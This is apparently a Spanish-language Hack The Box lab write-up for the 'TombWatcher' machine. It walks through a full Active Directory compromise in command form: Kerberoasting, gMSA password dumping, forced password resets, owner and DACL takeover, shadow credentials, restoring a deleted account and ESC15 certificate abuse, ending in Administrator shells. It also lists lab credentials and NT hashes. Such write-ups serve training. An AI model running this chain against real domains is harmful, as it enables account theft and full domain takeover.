---
hidden: true
icon: microsoft
---

# TombWatcher

{% embed url="https://app.hackthebox.com/machines/tombwatcher" %}

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

As is common in real life Windows pentests, you will start the TombWatcher box with credentials for the following account: henry / H3nry\_987TGV!

## Reconnaissance&#x20;

espace de travail

```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.232.167
```

<figure><img src="../../.gitbook/assets/image (3052).png" alt=""><figcaption></figcaption></figure>

scan nmap

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.232.167 -oG allPorts
```

> 53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49666,49695,49696,49698,49716,49732,54914

<figure><img src="../../.gitbook/assets/image (3053).png" alt=""><figcaption></figcaption></figure>

scan de versiones&#x20;

```bash
nmap -sCV -p53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49666,49695,49696,49698,49716,49732,54914 10.129.232.167 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (3081).png" alt=""><figcaption></figcaption></figure>

el dominiotombwatcher.htb es y lo ponmeos en el etc hosts

```bash
echo '10.129.232.167 dc01.tombwatcher.htb tombwatcher.htb' >> /etc/hosts
```

<figure><img src="../../.gitbook/assets/image (3054).png" alt=""><figcaption></figcaption></figure>

vamos a enumerar usuarios

```bash
nxc smb 10.129.232.167 -u 'henry' -p 'H3nry_987TGV!' --users | awk {'print $5'}
```

> Administrator\
> Guest\
> krbtgt\
> Henry\
> Alfred\
> sam\
> john

<figure><img src="../../.gitbook/assets/image (3082).png" alt=""><figcaption></figcaption></figure>

vamos a escanear con bloodhound

```bash
bloodhound-python -u 'henry' -p 'H3nry_987TGV!' -d tombwatcher.htb -dc DC01.tombwatcher.htb -ns 10.129.232.167 -c All --zip
```

y vemos que nuesdtro usuario tiene writespn sobre el usuario alfred

<figure><img src="../../.gitbook/assets/image (3083).png" alt=""><figcaption></figcaption></figure>

que explotamos de esta forma

```bash
faketime "$(rdate -n 10.129.232.167 -p | awk '{print $2, $3, $4}' | date -f - "+%Y-%m-%d %H:%M:%S")" zsh

targetedKerberoast.py -v -d 'tombwatcher.htb' -u 'henry' -p 'H3nry_987TGV!'
```

y conseugmimos su hash ntlm&#x20;

<figure><img src="../../.gitbook/assets/image (3084).png" alt=""><figcaption></figcaption></figure>

lo crackeamos y la contraseña es baketball

```bash
john --wordlist=`fzf-wordlists` hash 
```

<figure><img src="../../.gitbook/assets/image (3085).png" alt=""><figcaption></figcaption></figure>

este usuario vemos que tiene outbound object direct al grupo infrastructure y el permiso de add self

<figure><img src="../../.gitbook/assets/image (3086).png" alt=""><figcaption></figcaption></figure>

vamos a añadirnos&#x20;

```bash
bloodyAD --host "10.129.232.167" -d "tombwatcher.htb" -u "Alfred" -p "basketball" add groupMember "INFRASTRUCTURE" "Alfred"
```

y verimivamos&#x20;

```bash
net rpc group members "INFRASTRUCTURE" -U "tombwatcher.htb"/"alfred"%"basketball" -S "10.129.232.167"
```

<figure><img src="../../.gitbook/assets/image (3087).png" alt=""><figcaption></figcaption></figure>

y vemos que los miembros de estwgrupo tienen derecho a red gmsa password al usuario ANSIBLE dev esto permite lee et lassword de este usuario

<figure><img src="../../.gitbook/assets/image (3088).png" alt=""><figcaption></figcaption></figure>

de estra froma

```bash
gMSADumper.py -u 'alfred' -p 'basketball' -d 'tombwatcher.htb'
```

y consergumos el hashntl

<figure><img src="../../.gitbook/assets/image (3089).png" alt=""><figcaption></figcaption></figure>

y vemos que es correcto

```bash
nxc smb 10.129.232.167 -u 'ansible_dev$' -H 49ac0e043f08822a1d5ac558277e1cfb
```

<figure><img src="../../.gitbook/assets/image (3090).png" alt=""><figcaption></figcaption></figure>

vemos que este usuario tine el derecho de force change password al user sam

<figure><img src="../../.gitbook/assets/image (3091).png" alt=""><figcaption></figcaption></figure>

lo cambiimso asi

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.167 -u 'ansible_dev$' -H 49ac0e043f08822a1d5ac558277e1cfb -M change-password -o USER="Sam" NEWPASS='Password1234!'
```
{% endcode %}

entonces verificamos

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.167 -u 'Sam' -p 'Password1234!'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3092).png" alt=""><figcaption></figcaption></figure>

ahora veo que este usuario tien write iwner osbre john&#x20;

<figure><img src="../../.gitbook/assets/image (3093).png" alt=""><figcaption></figcaption></figure>

podemos cambiar el owner&#x20;

{% code overflow="wrap" %}
```bash
bloodyAD --host '10.129.232.167' -d 'tombwatcher.htb' -u 'sam' -p 'Password1234!' set owner 'john' 'sam' 
```
{% endcode %}

change full permision&#x20;

{% code overflow="wrap" %}
```bash
dacledit.py -action write -rights FullControl -principal sam -target john tombwatcher.htb/sam:Password1234!
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3095).png" alt=""><figcaption></figcaption></figure>

**Generate and recover NT hash print**

```bash
certipy shadow auto -u 'sam@tombwatcher.htb' -p 'Password1234!' -account 'john' -dc-ip '10.129.232.167' -target dc01.tombwatcher.htb -ns 10.129.232.167
```

<figure><img src="../../.gitbook/assets/image (3094).png" alt=""><figcaption></figcaption></figure>

este es el hashntlm de john ad9324754583e3e42b55aad4d3b8d2bf y nos genra tmabien un john.ccache&#x20;

y nos podemos conectar

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.232.167 -u 'John' -H ad9324754583e3e42b55aad4d3b8d2bf
```
{% endcode %}

y nos conectamos y recuepamos el flag&#x20;

<figure><img src="../../.gitbook/assets/image (3096).png" alt=""><figcaption></figcaption></figure>

vam mirar por certipy vuln&#x20;

{% code overflow="wrap" %}
```bash
certipy find \
  -u 'John@TOMBWATCHER.HTB' \
  -hashes 'ad9324754583e3e42b55aad4d3b8d2bf' \
  -target-ip "10.129.232.167" \
  -dc-ip "10.129.232.167" \
  -stdout -vulnerable
```
{% endcode %}

me dice que no hay nigun tempalte&#x20;

<figure><img src="../../.gitbook/assets/image (3103).png" alt=""><figcaption></figcaption></figure>

pero nuestro usuario tiene generic all sobre ADCS  y vamos

<figure><img src="../../.gitbook/assets/image (3105).png" alt=""><figcaption></figcaption></figure>

entonces vamos a filtrar por todos los objetos borrrados&#x20;

{% code overflow="wrap" %}
```bash
Get-ADObject -IncludeDeletedObjects -Filter {IsDeleted -eq $true}
```
{% endcode %}

enotnces nos encunetra cert admin

<figure><img src="../../.gitbook/assets/image (3112).png" alt=""><figcaption></figcaption></figure>

vamos a restaurarlo

{% code overflow="wrap" %}
```bash
Get-ADObject -Filter 'sAMAccountName -eq "cert_admin"' -IncludeDeletedObjects | Sort-Object -Property whenDeleted -Descending | Select-Object -First 1 | Restore-ADObject
```
{% endcode %}

y verificamso&#x20;

{% code overflow="wrap" %}
```bash
Get-ADUser cert_admin
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3114).png" alt=""><figcaption></figcaption></figure>

le cambiamos la password y lo acivamos&#x20;

{% code overflow="wrap" %}
```bash
Enable-ADAccount -Identity cert_admin

Set-ADAccountPassword -Identity cert_admin -Reset -NewPassword (ConvertTo-SecureString "CertPass" -AsPlainText -Force)
```
{% endcode %}

y vamos con este usuario a ver los cert vulns

{% code overflow="wrap" %}
```bash
nxc ldap 10.129.232.167 -u 'cert_admin' -p 'CertPass'  -M certipy-find
```
{% endcode %}

y vemos que este puede esploit ESC15

<figure><img src="../../.gitbook/assets/image (3118).png" alt=""><figcaption></figcaption></figure>

vamos a explotarlos

{% code overflow="wrap" %}
```bash
certipy req -u cert_admin -p 'CertPass' -dc-ip 10.129.232.167 -ca tombwatcher-CA-1 -template 'WebServer' -upn Administrator -sid 'S-1-5-21-1392491010-1358638721-2126982587-500' -application-policies 'Client Authentication'
```
{% endcode %}

me guarda los adminsitrator pfx

<figure><img src="../../.gitbook/assets/image (3124).png" alt=""><figcaption></figcaption></figure>

vamos a conectarnos por ldaps&#x20;

{% code overflow="wrap" %}
```bash
certipy auth -pfx administrator.pfx -dc-ip 10.129.232.167 -ldap-shell
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3138).png" alt=""><figcaption></figcaption></figure>

y cambiamos la contraseña a administrator

{% code overflow="wrap" %}
```bash
change_password Administrator 'Password1234!'
```
{% endcode %}

y nosconecatmos y reucperamos la password administrator

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.232.167 -u 'Administrator' -p 'Password1234!'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3139).png" alt=""><figcaption></figcaption></figure>
